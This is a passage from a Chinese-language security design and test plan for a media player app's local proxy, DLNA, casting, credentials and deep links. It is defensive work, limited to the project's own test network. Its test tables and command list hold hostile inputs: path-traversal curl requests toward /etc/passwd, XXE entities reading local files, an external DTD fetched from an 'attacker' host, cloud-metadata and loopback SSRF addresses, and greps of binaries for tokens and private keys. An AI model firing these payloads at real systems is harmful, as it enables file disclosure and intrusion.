- 请求行 ≤4KB；头总数 ≤64；头总大小 ≤8KB；URI ≤2KB；只接受 origin-form（`/s/...`），拒绝 absolute-form（`http://...`）。
- 方法只允许 `GET`、`HEAD`；`OPTIONS` 返回 405（DLNA 若必须，仅允许 `OPTIONS *` 并空响应——待设备验证）；任何请求体 → 413/400 并关闭。
- `Host` 头不参与路由；路由只用 path 中的 `<token>/<assetId>`。
- 路径段严格解码一次；拒绝 `%2f`、`%5c`、`%00`、`..`、`.`、空段、超长段（>255）、控制字符；文件名段仅用于 `Content-Disposition`/DLNA 显示，**不得**用于文件系统。
- 响应头白名单：`Content-Type`、`Content-Length`、`Content-Range`、`Accept-Ranges`、`ETag`、`Last-Modified`、`Cache-Control: no-store`、`X-Content-Type-Options: nosniff`、`Connection: close`；DLNA 额外 `contentFeatures.dlna.org`、`transferMode.dlna.org`（按设备要求，值固定）。
- 错误：400（语法）、401（token）、404（asset 不存在/已撤销）、405（方法）、413（请求体/头过大）、416（Range）、429（速率）、503（draining）；错误体固定短文本，不回显内部路径/上游 URL。

#### 4.1.4 SSRF / DNS pin / 重定向（在 11 矩阵上增补）

| 输入/行为 | 处置 | 说明 |
|---|---|---|
| `http://127.0.0.1/`、`http://[::1]/`、`http://[::ffff:127.0.0.1]/` | 拒绝 | IPv4-mapped IPv6 必须识别 |
| `http://2130706433/`、`http://0x7f000001/`、`http://0177.0.0.1/` | 拒绝 | 十进制/十六进制/八进制 IP 归一化后再判 |
| `http://169.254.169.254/`、`http://[fe80::1]/`、`http://[fd00::1]/` | 拒绝 | 云元数据/链路本地/ULA |
| `http://0.0.0.0/`、`0.0.0.0/8`、`224.0.0.0/4`、`255.255.255.255` | 拒绝 | 未指定/组播/广播 |
| `http://user:pass@host/` | 拒绝 | 凭据注入/日志 |
| `http://host:0/`、`:65536`、非数字端口 | 拒绝 | 端口解析 |
| `file:`、`data:`、`javascript:`、`intent:`、`content:` | 拒绝 | 协议越界 |
| 未登记的公网 host 作为代理上游 | 拒绝 | 只服务已登记源；已登记远程源必须 HTTPS + 用户确认，且不得借代理访问任意公网地址 |
| 302/307 到不同 origin | 拒绝 | 开放重定向 |
| 302 HTTPS→HTTP | 拒绝 | 降级 |
| 302 同 origin >2 跳 | 拒绝 | 循环/放大 |
| DNS 首次私网、二次公网 | 拒绝 | rebinding；只解析一次 |
| 响应 `Location` 含 userinfo/CRLF | 拒绝 | 头注入 |
| 上游返回 401/407 | 向内提示“源需要重新登录”，不透传 `WWW-Authenticate` | 防凭据探测 |
| 上游响应 > 声明长度/无限流 | 中断并 502 | 防内存/磁盘放大 |

#### 4.1.5 路径与文件

- 文件源：投屏开始前 `open(path, O_RDONLY|O_NOFOLLOW)` 得到 fd；`fstat` 记录 size/mtime/inode；后续 `pread(fd, offset, len)`；不把 URL 转成路径。
- 若必须按路径映射（M3 DLNA server）：`realpath` → 必须以允许根 + `/` 开头；拒绝根目录本身；拒绝符号链接/reparse point；大小写按文件系统实际；Unicode NFC/NFD 先归一化再比较。
- 文件名/标题：sanitize `/ \ : * ? " < > |` 与控制字符；长度 ≤255 字节；不覆盖已有文件；输出目录固定 `filesDir` 子目录。
- 分享/导出：只允许用户选择的副本；不导出源路径；不导出 DRM。

#### 4.1.6 Range、并发与资源（canonical 常量）

| 常量 | 值 | 来源/备注 |
|---|---|---|
| 单 Range 块上限 | 8MB | 09 C-12；11 未写，按 09 |
| 单次 socket 写 | 256KB | 11 X-08 |
| 并发 | 每 token 4；全局活动 4（**设计常量，待 CI/真机证据**；G-E5/G-E7 OPEN）；socket 硬顶 16（含 draining） | 见 F-03 与 G-T10 |
| 请求速率 | 每 token 20 req/s，burst 40；每 IP 40 req/s | 11；09 未写 |
| 空闲超时 | **会话空闲 90s**（连接级读超时 30s 为实现常量，不改变会话 TTL） | 11/09；与 ADR-004 一致 |
| 头/行/体 | 8KB/4KB/禁止 | 11 |
| 最大文件 | 未设上限，按 64 位 size；4GB+ 必测 | 11 |
| 写超时 | 30s；总请求 60s | 93 增补 |
| 接受超时 | 5s | 93 增补 |
| Token TTL | 2h（cast）；Wi-Fi 传输 30min | 09/07；见 F-01 |
| CPU | 按 92 §3.3 的 `PB-CAST-03` | 见 F-08 |

G-T10（代理常量 CI 一致性）门禁 **OPEN**，见 `docs/GATES.md`；上表为设计常量，CI/代码与真机证据未闭环前不得写“已验证”。

Range 解析规则：只接受 `bytes=start-end`、`start-`、`-suffix`；`start<=end`；`end=min(end,size-1)`；`start>=size` → 416；`suffix=0` → 416；多段逗号 → 416（或忽略 Range 返回 200，二选一但在会话内固定）；负数 → 416；超 64 位 → 416；`If-Range` 只接受强 ETag/日期，不匹配返回 200 全量。

#### 4.1.7 日志与错误

- 访问日志字段：时间、方法、状态、assetId、耗时、字节数、来源 IP 的 `/24` 或 `/64` 掩码；**不记录 token、完整 URI、上游 URL、文件名**。
- 错误日志：错误码 + 阶段；不记录异常 message 原文（可能含 URL）；native 层同样。
- 诊断：代理事件只进 `playback.jsonl` 的结构化字段（`proxy.start/stop/request/reject`），不含敏感值。

### 4.2 投屏与 DLNA 渲染器（C-04/C-05/C-06/C-12/C-07）

- 只允许 Engine A；投屏前本地 `pause` + 释放 Surface；恢复时重新 acquire SurfaceLease（K-04/K-13/C-10）。
- `AVMediaDescription.mediaUri` 必须是代理 URL；`startPosition` 当前进度；`prepare` 可先元数据，`start` 必须 mediaUri。
- 设备能力探测：`getSupportedDecoders`/`getSupportedHdrCapabilities`/`getRecommendedResolutionLevel`/`getSupportedPlaySpeeds`（@19）；不支持则明确提示并回本地，不转码。
- HLS：重写 manifest 中所有相对/绝对分片 URL 到同一 token 作用域；`#EXT-X-KEY` 的 URI 同样重写或拒绝；不缓存整片；不跨 origin 未登记。**逐分片/key URI 校验属 G-T1 门禁（OPEN，见 `docs/GATES.md`），关闭前不得宣称逐跳校验。**
- 投屏失败：幂等 `stopCasting()` → 停代理 → 重建 Surface → `seek(lastPosition)` → 恢复；最多一次自动重连；UI banner 200ms。
- DLNA 渲染器：只使用系统 picker/AVCastPicker；第三方 DLNA 渲染器 P2/M3；无认证 → 用户确认 + 只读 + 不暴露目录 + 不传凭据。
- 禁止：镜像投屏误导、DRM 绕过、防盗链绕过、把 `file://` 交给接收端、把 SMB 密码放进 SOAP。

### 4.3 DLNA 控制点（X-09/N-10）

| 项 | 硬上限 | 失败处置 |
|---|---|---|
| SSDP 发送 | 每 2s ≤1 条；总 3s；随机 jitter 0–500ms；TTL=2；`setLoopbackMode(false)` | 超时 → 空态 + 手动输入 |
| SSDP 响应 | 只接受单播；≤8KB；来源私网/链路本地；USN 去重；≤100 设备 | 忽略并计数 |
| 设备描述 | HTTP 2s；≤1MB；0 重定向；HTTP/HTTPS；无 userinfo | 标记“不可用” |
| XML | 1MB（描述/SOAP）；DIDL 4MB；深度 32；属性 64；单文本 64KB；节点 10000 | 中止/丢弃设备 |
| DTD/实体 | 一律拒绝；不加载外部 DTD/XInclude | 丢弃并计数 |
| LOCATION | http/https；私网/同网段；端口 1–65535；无 userinfo/fragment | 丢弃 |
| controlURL | 与 LOCATION 同 origin | 拒绝 |
| SOAP 动作 | `Browse/GetProtocolInfo/GetTransportInfo/Play/Pause/Stop/Seek/SetAVTransportURI` | 拒绝并记录 |
| `SetAVTransportURI` | 只接受本应用代理 URL 或用户确认的 LAN URL | 拒绝 |
| 解析线程 | TaskPool；不阻塞 UI | 超时降级 |

### 4.4 凭据、日志、TLS/cleartext（X-05/X-06/X-07）

- 凭据：Asset alias `cred.<scheme>.<serverUUID>`；`ACCESSIBILITY=DEVICE_UNLOCKED`；`AUTH_TYPE=NONE`（默认）；`SYNC_TYPE=NEVER`；不设 `IS_PERSISTENT`；`DATA_LABEL_CRITICAL_1=scheme|serverUUID`；存在性检查用 `ATTRIBUTES`；连接时才 `ALL`；用完丢引用；native 用后清零。
- URL：`url.URL` 解析后去掉 userinfo；query 中的 `token/signature/key/password` 一律脱敏；历史只存 scheme+host+path 模板。
- 日志：格式串只允许静态文本 + `%{private}`/`%{public}`；变量默认 private；禁止 `console.log`；禁止拼接后整体 public；`Redactor` 规则固定版本；诊断导出二次扫描（URL、`password=`、`token=`、`Authorization`、`smb://`、`file://`、`/data/`）。
- Release：`app.json5` `debug=false`；`buildOption.debuggable=false`；关 asan/tsan；native `-s`；不申请 `ALLOW_COREDUMP`；`setrlimit(RLIMIT_CORE,0)`。
- TLS：**唯一配置源裁决（ADR-004）**：以系统实际读取的 `app.json5 app.network.securityConfig`（或实测的 `network_config.json`）为准，只维护一份生成源；`cleartextTraffic=false` 为默认与发布基线；`securityConfig.domainSettings` 只放行必要 LAN 域（是否支持 IP/动态 LAN IP 待验证，SEC-045/046/050）；**系统不能按 LAN IP 放行时，依赖明文 LAN HTTP 的功能明确不可用，不退回全局明文**；应用层 `assertCleartextAllowed(url)` 只放行 RFC1918/link-local + 用户确认；每次重定向重校验；HLS/DASH 逐分片需 loader/代理路径（SEC-049），不能只校验 manifest（G-T1 OPEN，见 `docs/GATES.md`）；证书错误显示原因，不提供全局忽略；按 host pin（SHA-256）支持双 pin 轮换。
- API 门控：API20 无 `5411012`/`6612007`，应用层必须自行拦截；`isCleartextPermitted` @18、`verifyCertChain` @26 仅用于诊断/预检，不能替代实际连接校验。

### 4.5 深链/Open With/分享（X-12/G-18/G-27）

校验顺序（任何一步失败即终止，不产生副作用）：

1. `Want`/`uri` 存在且类型正确；长度 ≤4096。
2. scheme 白名单：深链 `hyplayer`；Open With `file`/`content`（系统授权）；App Linking `https` 仅未来上架评估。
3. host 白名单：`open`/`play`；path 前缀白名单。
4. 参数名白名单：`url`/`id`/`title`；其他忽略。
5. 单次 percent-decode；拒绝 CRLF/NUL/控制字符/双重编码。
6. `url` 必须绝对 URL；scheme 限 `http/https/smb/webdav`；拒绝 userinfo；拒绝 `file:`/`data:`/`javascript:`/`intent:`。
7. 本地文件只接受系统 Want 授予的 `file://`/`content://`；`fs.open` 验证可读；不拼路径。
8. 显示来源应用/主机/文件名；用户确认后才打开；不自动播放。
9. 分享：只分享用户选择的副本/脱敏链接；DRM/隐私锁禁用；token 一次性、短 TTL、与投屏 token 隔离；导出文件名 sanitize。
10. 日志只记录 scheme/host，不记录 query。

### 4.6 媒体/字幕/播放列表解析边界

| 解析器 | 上限/规则 | 失败处置 | 主责 |
|---|---|---|---|
| MP4 box | 前缀 64KB + moov 偏移；box size ≤ 文件长度；嵌套 ≤8；表项 ≤1e6；字符串 ≤64KB；64 位溢出检查；不按不可信 size 分配 >16MB | 报错/停止 | K-26 |
| MKV/EBML | 深度 ≤16；元素大小 ≤文件；Cues 表项 ≤1e6；未知元素跳过有上限 | 报错/禁用 seek | K-26 |
| TS | 同步字节 0x47；PAT/PMT 循环上限；包计数上限 | 报错 | K-26 |
| HLS/MPD | 清单 ≤4MB；行 ≤8KB；分片数 ≤10000；URL 逐条校验 | 报错/降级 | N-02/N-03 |
| SRT/VTT/ASS/SMI | 单文件 ≤10MB；行 ≤8KB；cue ≤200k；ASS 字体 M1 忽略；不执行 HTML/JS/CSS `url()` | 截断/提示 | S-01..S-04 |
| TTML | ≤10MB；深度 ≤64；节点 ≤100k；拒 DOCTYPE/ENTITY/XInclude；不加载外部字体 | 拒绝并记安全日志 | S-13 |
| M3U/PLS | ≤1MB；条数 ≤10000；行长 ≤8KB；路径不直接 `fs.open`；URL 白名单 | 拒绝危险条目 | L-13 |
| NFO | ≤1MB；拒 DTD/实体；只读白名单字段 | 跳过刮削 | L-17 |
| 字体 | 仅沙箱/内存；大小/类型限制；FreeType 失败即丢弃；不写系统字体目录 | 回退系统字体 | S-14 |

### 4.7 供应链与 SBOM（X-11/K-37/K-38/K-40）

- FFmpeg 的源码 pin 由 K-37 的构建脚本锁定。libsmb2 的源码 pin 见 K-38。其他构建版本见 12 章 pin 表，包括 libcurl 8.23.0、OpenSSL 3.5.x。11 章的 8.19.0+ 是 libcurl 的最低基线。[K-37 构建配置](12-build-native.md#k-37-ffmpeg-lgpl-构建配置) · [K-38 构建配置](12-build-native.md#k-38-libsmb2--libcurl-构建与-pin)
- FFmpeg：`--disable-gpl --disable-nonfree --disable-network --disable-autodetect --disable-programs --disable-doc --enable-shared --disable-static`；`avcodec_configuration()` 断言；符号扫描无 GPL；源码/构建脚本/`config.log`/重链接材料/NOTICE 随包。
- libsmb2 的现行 pin 和上游修复见 K-38，CVE-2025-57632 覆盖待验。SMB 在 G-E2 关闭前保持禁用。接入要求必需签名与显式 seal 策略，禁止 SMB1、guest、NTLMv1 和 `NTLM_USER_FILE`。[K-38 构建配置](12-build-native.md#k-38-libsmb2--libcurl-构建与-pin)
- libcurl：8.23.0；关闭 SMB/FTP/LDAP/Telnet/TFTP/MQTT/RTSP；`CURLOPT_SSL_VERIFYPEER=1`、`VERIFYHOST=2`；不加载 `.netrc`；Release 禁 verbose。
- SBOM：CycloneDX 1.6 JSON；字段 name/version/supplier/hash/PURL/license/source/build flags/patch；每次 ABI/发布生成；与二进制哈希一致。
- CI 门禁：`syft` + `grype`/`osv-scanner`/`cve-bin-tool`；高危可修复阻断；例外书面接受 + 截止日期；许可证扫描阻断 GPL/nonfree；`llvm-readelf` 检查依赖/对齐；`hap-sign-tool verify-app`。
- 签名：私钥/证书/口令只经 CI secret；不入库、不进日志、不进 HAP；构建机最小权限。
- 已知结构冲突：`--disable-network` 与 RTSP/RTMP；HAP 签名与 LGPL 重链接；二者必须在 M2 前书面裁决（见 10 节）。
- G-T2 的 libass 供应链门禁保持 **OPEN**。G-T3 已完成 PGS/VobSub 外挂样本解码和许可溯源。S-12 播放器接入与 G-E4 发行 LGPL 待验。[G-T3 位图字幕设备复验](https://github.com/zbhydra/hy-player/blob/8b6fe95c9829677763f8f24351eeaa55dd708512/docs/evidence/F3-subtitles.md#g-t3-位图字幕设备复验与关闭)

### 4.8 测试与诊断设施自身

- `TestHooks`/伪随机种子/固定时钟/网络注入/能力覆写只在 `debug`/`ohosTest`；Release 构建必须能证明不包含（源码条件编译 + 产物字符串扫描）。
- 诊断包：本地生成、用户主动、不上传；manifest 带 `redactionVersion`；二次脱敏；分享后删除；≤5MB（2MB 日志 + 2000 条事件）；`GET_NETWORK_INFO` 可选，未声明则省略网络段。
- 测试工具（FFmpeg CLI 等）不得进 HAP；GPL/nonfree 工具产物不得进包。

## 5. 安全测试设计（X-14）

### 5.1 测试层级与门禁

| 层 | 内容 | 工具 | 触发 | 门禁 |
|---|---|---|---|---|
| 静态 | 禁用 API（`console.log`、`eval`、明文 `http://`、`setWindowPrivacyMode(false)` 误用）、危险权限、硬编码密钥、GPL 符号 | ESLint 自定义规则、grep、`llvm-nm` | 每 PR | 阻断 |
| 单元 | token 比较/路径规范化/Range/XML 拒绝/深链解析/脱敏 | Hypium（ArkTS） | 每 PR | 阻断 |
| 组件/集成 | 代理状态机、DLNA 解析、投屏回滚、Asset 存取、日志 | Hypium + mock server | 每 PR | 阻断 |
| 动态/DAST | 代理 HTTP fuzz、路径/Range/token、DLNA XML、深链 | 自研 Python/`curl`/`ffuf`/`nmap` | nightly | P0/P1 阻断 |
| 原生 fuzz | FFmpeg demux、libsmb2 PDU、字体/XML（native harness） | libFuzzer/AFL++ + ASan/UBSan | nightly/发布前 | 崩溃/越界阻断 |
| 真机渗透 | 同网段攻击、投屏接收端、DLNA 设备、Wi-Fi 传输、锁屏 | 手工 + 脚本 | M1.5/M2 | P0 阻断 |
| 供应链 | SBOM/CVE/许可证/ELF | syft/grype/osv-scanner/readelf | 每次构建 | 阻断 |

### 5.2 工具与命令（可执行）

```bash
# 设备/构建/权限
hdc list targets -v
hdc install -r entry-default-signed.hap
hdc shell bm dump -n com.hyplayer.app | grep -i permission
hdc shell aa test -b com.hyplayer.app -m entry -s unittest OpenHarmonyTestRunner -s timeout 60000

# 日志/现场（先看 hilog -h，参数随版本）
hdc shell hilog -h
hdc shell hilog | grep -i "hyplayer\|<module>"
hdc shell hilog -r   # 清空（按设备支持）
hdc file recv /data/log/hilog/ ./evidence/  # 路径按设备

# UI/截图/布局
hdc shell uitest dumpLayout -p /data/local/tmp/layout.json
hdc shell uitest screenCap -p /data/local/tmp/screen.png
hdc file recv /data/local/tmp/layout.json ./evidence/

# 弱网（手机/平板）
hdc shell netcopilot -h
hdc shell netcopilot <preset>   # 具体参数以设备 -h 为准

# 从 PC 侧攻击代理（仅自己的测试网）
nmap -sT -Pn -p <proxy_port> <phone_lan_ip>
curl -v --path-as-is "http://<ip>:<port>/s/<token>/<asset>/../../etc/passwd"
curl -v -H "Range: bytes=0-1,2-3" "http://<ip>:<port>/s/<token>/<asset>"
curl -v -X POST --data-binary @big.bin "http://<ip>:<port>/s/<token>/<asset>"
curl -v --path-as-is "http://<ip>:<port>/s/../s/<token>/<asset>"

# TLS/重定向/证书
openssl s_client -connect <host>:443 -servername <host> -showcerts </dev/null
curl -vk --max-time 5 "https://<host>/"
curl -v -L --max-redirs 5 "http://<host>/redirect"

# DLNA 恶意样本/抓包
tcpdump -i any -w dlna.pcap 'udp port 1900 or tcp port <desc_port>'
# 用可控 HTTP 服务记录 LOCATION 被访问（证明 SSRF）
python -m http.server 18080 --bind 0.0.0.0   # 仅测试网；脚本目录与样本分离
# XXE：构造 <!DOCTYPE ... SYSTEM "file:///etc/passwd"> 并在解析后检查无文件内容
# billion laughs：实体递归样本；观察内存/CPU 上限

# 供应链
syft dir:. -o cyclonedx-json > SBOM.cdx.json
grype sbom:SBOM.cdx.json --fail-on high
osv-scanner -r .
cve-bin-tool .
llvm-readelf -dW libs/arm64-v8a/*.so
llvm-nm -D --defined-only libs/arm64-v8a/libavcodec.so | grep -i gpl
strings libs/arm64-v8a/*.so | grep -i "password\|token\|BEGIN PRIVATE"
```

> 说明：`hdc`/`uitest`/`netcopilot` 子命令随设备版本变化，执行前先 `-h`；不得把未验证命令硬编码进 CI。所有攻击测试只在本项目自建测试网/自有设备上执行。

### 5.3 用例表（SEC-001..SEC-080）

> 分组与主责 ID（用于回填 ROADMAP/证据）：SEC-001..020 → C-05/C-12/X-08/N-07/K-03；SEC-021..030 → X-09/N-10/C-07；SEC-031..036 → C-04/C-05/C-06/C-12/K-17；SEC-037..044 → X-05/X-06/T-08；SEC-045..052 → X-07/N-01/N-06；SEC-053..060 → X-12/G-18/G-27；SEC-061..068 → K-26/K-25/S-01..S-17/L-13/L-17；SEC-069..080 → L-18/X-03/C-17/T-15/K-40/X-11。

> 等级 E/D/C；`证据` 列是必须归档的最小集合。所有“期望”必须可断言（状态码/日志/界面/抓包/内存/fd）。

#### 代理（SEC-001..SEC-020）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-001 | token 不可猜 | 统计 1000 次生成长度/字符集/熵；不重复 | 22 字符 Base64URL；无重复；无顺序 | E | 单测输出 |
| SEC-002 | 无 token | `GET /s//<asset>`、`/s/null/<asset>` | 401，不查 asset | E | 响应+日志 |
| SEC-003 | 时序 | 正确/错误 token 各 1000 次计时 | 无显著差异（p95 差 <5%） | E | 计时报告 |
| SEC-004 | token 不落盘 | 全盘 grep token；日志 grep | 0 命中 | E | grep 输出 |
| SEC-005 | token 不进响应 | 错误响应体/头 | 不含 token/内部路径 | E | 响应转储 |
| SEC-006 | 过期 | 伪造过期 token；等待 TTL（可配置短 TTL 测试） | 401；不延长 | E | 状态机日志 |
| SEC-007 | 重放 | 同一 token 第二次 cast 后使用 | 旧 token 401 | E | 响应 |
| SEC-008 | SSRF loopback | `127.0.0.1`、`[::1]`、`[::ffff:127.0.0.1]` | 拒绝；无连接 | E | 拒绝日志+抓包 |
| SEC-009 | SSRF 元数据 | `169.254.169.254`、`[fe80::1]`、`[fd00::1]` | 拒绝 | E | 同上 |
| SEC-010 | SSRF 数字 IP | `2130706433`、`0x7f000001`、`0177.0.0.1` | 归一化后拒绝 | E | 同上 |
| SEC-011 | SSRF 0.0.0.0/组播 | `0.0.0.0`、`224.0.0.1`、`255.255.255.255` | 拒绝 | E | 同上 |
| SEC-012 | userinfo | `http://u:p@host/` | 拒绝 | E | 同上 |
| SEC-013 | 协议越界 | `file:`、`data:`、`javascript:`、`intent:` | 拒绝 | E | 同上 |
| SEC-014 | 重定向 | 302 到不同 origin / https→http / 3 跳 | 拒绝；不跟随 | E | 恶意服务端日志 |
| SEC-015 | 路径穿越 | `..`、`%2e%2e`、`%2f`、`%5c`、`%00`、Unicode 归一化 | 400/404；不读文件 | E | 响应+fuzz |
| SEC-016 | 绝对/畸形 URI | absolute-form、`Host` 混淆、超长 URI | 400；不断言 Host | E | 响应 |
| SEC-017 | Range | 多段/负数/超长/`start>=size`/`suffix=0` | 416 或 200（固定策略）；不越界 | E | 响应 |
| SEC-018 | 方法与体 | POST/PUT/CONNECT/带体 GET | 405/413；连接关闭 | E | 响应 |
| SEC-019 | 并发/fd | 16 并发 + 持续请求 10min | 429/排队；fd 不增长；内存 <32MB | E/D | `hidumper`/Profiler |
| SEC-020 | 停服 | cast 结束/断网/退出/空闲 90s | 端口不可达；token 401 | E/D | connect 失败+日志 |

#### DLNA（SEC-021..SEC-030）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-021 | XXE 文件读 | `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` | 拒绝；无文件内容 | E | 解析日志+文件探针 |
| SEC-022 | 外部 DTD | `<!DOCTYPE ... SYSTEM "http://attacker/x.dtd">` | 不发起请求 | E | 攻击者 HTTP 日志 |
| SEC-023 | billion laughs | 多层实体递归 | 中止；CPU/内存不爆 | E | 资源曲线 |
| SEC-024 | 超大/深嵌套 | 2MB、深度 33、节点 10001 | 中止/丢弃设备 | E | 日志 |
| SEC-025 | LOCATION 伪造 | loopback/公网/userinfo/重定向 | 丢弃；不请求 | E | 抓包 |
| SEC-026 | 同网段校验 | LOCATION 指向不同网段 | 丢弃 | E | 抓包 |
| SEC-027 | SSDP 伪造/洪泛 | 1000 个伪造响应/秒 | 限速；设备数 ≤100；UI 不卡 | E/D | 抓包+帧率 |
| SEC-028 | controlURL 跨 origin | 描述来自 A、control 指向 B | 拒绝 | E | 日志 |
| SEC-029 | 设备名欺骗 | 名称含 HTML/超长/控制字符 | 纯文本；截断；不执行 | E | 截图 |
| SEC-030 | 真实设备 | 电视/音箱/AVR/路由器 AP 隔离 | 发现/浏览/播放；失败不崩溃 | D | 设备清单+录屏 |

#### 投屏（SEC-031..SEC-036）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-031 | mediaUri 不含本地路径 | 本地/SMB/WebDAV 源投屏 | mediaUri 只含代理 URL；无 file/smb/凭据 | E/D | 状态机日志+抓包 |
| SEC-032 | token 轮换 | 连续两次 cast | 旧 token 失效 | E | 响应 |
| SEC-033 | 接收端重放 | 会话内重复 GET；会话结束再 GET | 会话内可（能力凭据）；结束 401 | D | 抓包 |
| SEC-034 | HLS 分片 | 投 HLS；检查分片 URL | 全部分片走 token；无跨 origin 直连 | D | 抓包 |
| SEC-035 | 回滚 | 断网/关远端/退出/来电 | 本地恢复；进度 ±2s；无双声 | D | 录屏+日志 |
| SEC-036 | DRM/不支持 | DRM/HDR 不支持设备 | 明确提示；不转码；不绕过 | C/D | 错误码+截图 |

#### 凭据/日志/诊断（SEC-037..SEC-044）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-037 | 凭据存储 | 保存/读取/更新/删除/重启/卸载重装 | 只在 Asset；重装不保留（默认） | E | Asset 查询+日志 |
| SEC-038 | 凭据不进 URL | 输入 `smb://user:pass@host` | 拒绝/剥离；历史无密码 | E | 历史/日志 grep |
| SEC-039 | 日志脱敏 | URL 带 userinfo/query token、SMB 密码、中文路径 | 全部 private/替换 | E | hilog |
| SEC-040 | 诊断包 | 构造敏感数据后导出 | 解压二次扫描 0 命中 | E | zip 解包报告 |
| SEC-041 | coredump | 崩溃后检查 | 不产生/不上传；无明文密码 | E/D | 文件扫描 |
| SEC-042 | Release 配置 | `strings`/`grep` 测试密码/调试串 | 0 命中 | E | 扫描输出 |
| SEC-043 | Asset 异常 | 24000002/3/5/7/9/17 注入 | 明确降级；不绕过锁 | E | 单测 |
| SEC-044 | 备份 | 导出/恢复 | 不含凭据；锁策略可恢复 | E | 包解包 |

#### TLS/cleartext/网络（SEC-045..SEC-052）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-045 | 远程 HTTP | `http://example.com/v.mp4` | 默认拦截；二次确认；仅本次 | E | 截图+日志 |
| SEC-046 | LAN HTTP | 局域网源 | 允许但标注；仅 LAN | E/D | 截图 |
| SEC-047 | 证书错误 | 自签/过期/错域名 | 显示原因；无“忽略全部” | E | 截图+错误码 |
| SEC-048 | 重定向降级 | HTTPS→HTTP | 拒绝 | E | 抓包 |
| SEC-049 | HLS 分片降级 | 主清单 HTTPS、分片 HTTP | 拒绝/逐跳校验 | E/D | 抓包 |
| SEC-050 | API20 明文 | API20 设备无 5411012 | 应用层拦截生效 | C/D | 设备日志 |
| SEC-051 | pinning | 固定指纹/变更指纹 | 匹配通过；变更拒绝并提示 | D | 日志 |
| SEC-052 | DNS rebinding | 首次私网、二次公网 | 使用 pin IP；不请求公网 | E | 抓包 |

#### 深链/分享（SEC-053..SEC-060）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-053 | 任意文件读 | `hyplayer://open?url=file:///etc/passwd` | 拒绝 | E | 响应 |
| SEC-054 | 双重编码 | `%252e%252e`、`%00`、CRLF | 单次解码后拒绝 | E | 模糊测试 |
| SEC-055 | userinfo | `smb://u:p@host` | 拒绝/剥离 | E | 响应 |
| SEC-056 | 超长/嵌套 | 8KB+、嵌套参数 | 拒绝；不崩溃 | E | 模糊测试 |
| SEC-057 | 外源确认 | 浏览器/其他应用打开 | 显示来源；确认后播放 | E | 截图 |
| SEC-058 | 分享 token | 分享链接 | 一次性/短 TTL/与投屏隔离 | E | 链接检查 |
| SEC-059 | DRM 分享 | DRM 内容 | 禁用/提示 | C | UI |
| SEC-060 | Open With 100 次 | 文件管理器反复打开 | 无泄漏/无 ANR | D | `hidumper` |

#### 媒体/字幕/播放列表（SEC-061..SEC-068）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-061 | 畸形 MP4 | size=0/负数/超大/循环 box | 报错；不 OOM | E | 崩溃/内存 |
| SEC-062 | 畸形 MKV/TS | 深嵌套/截断/坏 EBML | 报错/降级 | E | 同上 |
| SEC-063 | 超大字幕 | 11MB/10 万行 | 拒绝/截断；不阻塞首帧 | E | 时间/内存 |
| SEC-064 | TTML XXE | DOCTYPE/ENTITY | 拒绝；无请求 | E | 日志 |
| SEC-065 | 恶意字体 | 畸形 TTF/超大 | FreeType 失败即丢弃；回退 | E | 日志 |
| SEC-066 | M3U/PLS 穿越 | `../../etc/passwd`、`file://` | 拒绝危险条目 | E | 解析结果 |
| SEC-067 | NFO XXE | 外部实体 | 拒绝；不读文件 | E | 日志 |
| SEC-068 | zip-slip | `../evil` 条目 | 拒绝；不写越界 | E | 文件系统检查 |

#### Wi-Fi 传输/外壳/测试（SEC-069..SEC-080）

| ID | 目标 | 方法/输入 | 期望 | 等级 | 证据 |
|---|---|---|---|---|---|
| SEC-069 | 绑定范围 | 从蜂窝/其他网卡访问 | 不可达 | E/D | connect 失败 |
| SEC-070 | 未授权上传 | 错 token/无 token | 404/401；不写文件 | E | 响应+目录 |
| SEC-071 | 路径穿越上传 | 文件名 `../x`、`%2e%2e`、绝对路径 | basename/拒绝；不越界 | E | 目录检查 |
| SEC-072 | 超大/慢速 | 4GB+/慢 POST | 413/507/超时；.part 清理 | E/D | 日志+磁盘 |
| SEC-073 | 锁屏隐私 | 锁屏/多任务缩略图 | 标题/封面隐藏；遮罩 | D | 截图 |
| SEC-074 | PiP 隐私 | 隐私锁 + PiP | 不显示敏感 UI；不截图泄露 | D | 截图 |
| SEC-075 | Release 后门 | `strings`/源码扫描 | 无 TestHooks/固定种子 | E | 扫描输出 |
| SEC-076 | 诊断分享 | 分享取消/成功/跨应用 | 不泄露；可删除 | E | 分享结果 |
| SEC-077 | SBOM 一致性 | SBOM vs 二进制哈希 | 一致 | E | 报告 |
| SEC-078 | CVE 门禁 | 扫描 pin 版本 | 无未接受高危 | E | 扫描报告 |
| SEC-079 | 许可证 | `avcodec_configuration`/符号 | 无 GPL/nonfree/network | E | 输出 |
| SEC-080 | 签名/secret | CI 日志/仓库扫描 | 无私钥/口令 | E | 扫描输出 |

### 5.4 Fuzz 目标与通过标准

> 目标与主责 ID：F-01 → X-09/S-13/L-17；F-02 → L-13；F-03 → S-01..S-04；F-04 → K-26/K-25；F-05 → X-08/C-12；F-06 → X-12/G-27；F-07 → X-10/K-38；F-08 → L-04/S-04；F-09 → X-08/C-12；F-10 → S-14。

| ID | 目标 | 语料 | 工具 | 通过标准 |
|---|---|---|---|---|
| F-01 | DLNA/描述/TTML/NFO XML | XXE、DTD、实体膨胀、深嵌套、畸形 UTF-8 | ArkTS 属性测试 + native libxml harness（如自建） | 24h 0 崩溃/0 OOM/0 挂起 >5s；无文件/网络请求 |
| F-02 | M3U/PLS | 超长行、10k 条、路径穿越、编码 | Hypium 属性测试 | 0 越界；危险条目全拒绝 |
| F-03 | SRT/VTT/ASS/SMI/SUB | 坏时间轴、重叠、超大、HTML/实体 | Hypium | 0 崩溃；≤10MB；首帧不阻塞 |
